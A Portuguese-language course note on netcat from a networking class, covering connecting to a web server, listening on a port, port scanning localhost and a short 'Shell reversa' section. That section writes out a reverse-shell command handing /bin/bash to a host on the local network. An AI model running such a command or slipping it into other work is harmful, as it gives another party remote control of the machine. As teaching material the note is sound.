---
tags: [curso, redes, solyd, netcat]
tipo: curso
fonte: "Solyd"
---

# NetCat

O `nc` (NetCat) pode se conectar a qualquer host e porta.

## Acessando o Google por NetCat

```bash
nc google.com 80
```

Saída da conexão:

```text
asds
HTTP/1.0 400 Bad Request
Content-Type: text/html; charset=UTF-8
Referrer-Policy: no-referrer
Content-Length: 1555
Date: Thu, 17 Dec 2026 09:53:23 GMT
```

## Escutando portas

```bash
nc -lvp 8000
```

```text
listening on [any] 8000 ...
connect to [127.0.0.1] from localhost [127.0.0.1] 42272
```

- `-l` listen
- `-v` verbose
- `-p` port

## Interceptando pacotes com Wireshark

![[Pasted image 20261217070058.png]]

Three-way handshake TCP:

![[Pasted image 20261217070324.png]]

## Scan de portas abertas na rede

```bash
nc -zv 127.0.0.1 1-40000   # intervalo de portas
```

```text
localhost [127.0.0.1] 39722 (?) open
```

## Shell reversa

Aqui passando acesso ao meu bash para quem se conectar:

```bash
nc -e /bin/bash 192.168.1.8 <porta>
```

## Links relacionados

- [[Cursos/Solyd/Redes/_index|Índice de Redes]]
- [[NCat]]
- [[NGROK]]
- [[SOCAT]]
- [[Cursos/Solyd/Redes/Introdução|Introdução a Redes]]
